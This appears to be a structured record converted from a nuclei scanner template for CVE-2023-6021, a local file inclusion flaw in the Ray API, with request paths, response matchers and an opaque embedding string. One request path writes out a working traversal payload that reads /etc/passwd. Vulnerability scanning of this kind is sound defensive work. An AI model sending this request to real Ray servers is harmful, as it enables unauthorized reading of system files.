# Slot: 98ebf0bbce8cc5d0
## Domain
security/nuclei/high

## Invariant
Ray API - Local File Inclusion

## Context
tags: cve, cve2023, lfi, ray, oos, ray_project, vuln
cwe: CWE-22, CWE-29
provenance: nuclei-templates/http/cves/2023/CVE-2023-6021.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/nodes?view=summary', '{{BaseURL}}/api/v0/logs/file?node_id={{nodeid}}&filename=../../../../../etc%2fpasswd&lines=50000']

## Gate
- regex part=body_2 values=['root:.*:0:0:'] cond=or
- word part=header_2 values=['text/plain', 'aiohttp'] cond=and
- status part=body values=[200] cond=or

## Embedding
8OH+8Cfe+fvtAQ7w///49/gK+vYQABXz8h359grJAPbzAgb88vbzDQv5/fzrBPwJDQ0N6PkM+u4VDvIOCQzLCRAXAP/2A+kKDiQiCwz7BPXs/+8AAAwDGBMN9+ETBvP+LgTyf/EA//ANA/TuCwwLCP7oBuz0Avj8AQEVBPoIDxISFgX5+QT5CwH0CwUFAO//CxXgGPzr9RnSFPntDwf6GQv5CzHj3fkNEAIE+RTy/wP9Fu8F6f7pDvbx+QAC+er+6/EO+gPyAvcnEAga5Pby8/368PoNFc8EB/oR+vD175b67fXq4QAK4wQMDfvf+fsa9/MT9gDoAREAMgb97QoKCesACvoiEBkAAvnlFe4FBhD5AA/7DAn06gIF+AD/9P0UAADzGgMDFfbs/wj1AgcCFPj6BvwWB/oYAQzzBfkQBp4DIwXyCBvx6QcBEgT/+BwXDhj3/wJAAu0J/Bv9DAMTAgoHChMPAu3z++UG+eL7/v/sAvz0/AgWAujzDRbzGhT4

## Metadata
- source: marked
- severity: high
